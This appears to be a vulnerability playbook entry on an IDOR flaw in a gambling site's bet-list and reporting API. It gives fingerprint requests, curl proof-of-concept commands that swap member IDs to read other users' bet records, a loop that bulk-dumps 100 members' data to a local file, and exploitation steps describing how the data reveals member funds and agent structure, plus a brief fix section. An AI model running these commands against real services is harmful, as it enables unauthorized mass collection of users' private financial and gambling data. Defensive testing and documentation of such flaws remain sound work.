---
title: Bet List / Turnover API IDOR Bulk Pull (Site-Wide Member Data)
cve: None (business logic)
severity: high
cvss: 8.6
product: In-house bet list and reporting API (gambling)
versions: Any
ports: 80, 443
keywords: bet list, turnover, idor, broken access control, bulk, reporting
entry: /api/bet/list?uid=  /api/report/bet
verified: false
sources: Compiled from public material (business logic class, no CVE)
---

## Fingerprint

```
GET /api/bet/list?uid=1001&page=1&size=20
GET /api/report/bet?startDate=..&endDate=..
GET /api/order/history?memberId=
```

## Prerequisites

- Regular member token; API accepts uid/memberId parameters.

## PoC

```bash
# 1) Own bet list (baseline)
curl -s 'https://target/api/bet/list?uid=<self>&page=1&size=20' -H "Authorization: Bearer <t>" | head -c 300

# 2) Swap uid to enumerate others
for u in 1001 1002 1003; do
  echo "== $u"
  curl -s "https://target/api/bet/list?uid=$u&page=1&size=20" -H "Authorization: Bearer <t>" | head -c 200
done
# Verdict: returns other users' bet records (including betAmount/win/lose) = hit

# 3) Bulk pull (rate-limited, don't crash it)
for u in $(seq 1001 1100); do curl -s "https://target/api/bet/list?uid=$u&size=100" -H "Authorization: Bearer <t>" >> /tmp/bets.jsonl; done
wc -l /tmp/bets.jsonl
```

## Exploitation Steps

1. First do step 2 (single-user comparison) to confirm no row-level authorization;
2. Then a small batch (100 uids) to demonstrate scale; do not pull the entire site;
3. The data can be used to infer member funds and agent structure — use as impact evidence;
4. Evidence: bet list responses for other users' uids (masked phone/card numbers).

## Fix and Mitigation

- Filter the API by the uid in the token, ignore the uid in the request; agents can only view their own downlines.
- Add rate limiting and auditing.

## References

- OWASP API Security Top 10 API1 BOLA.
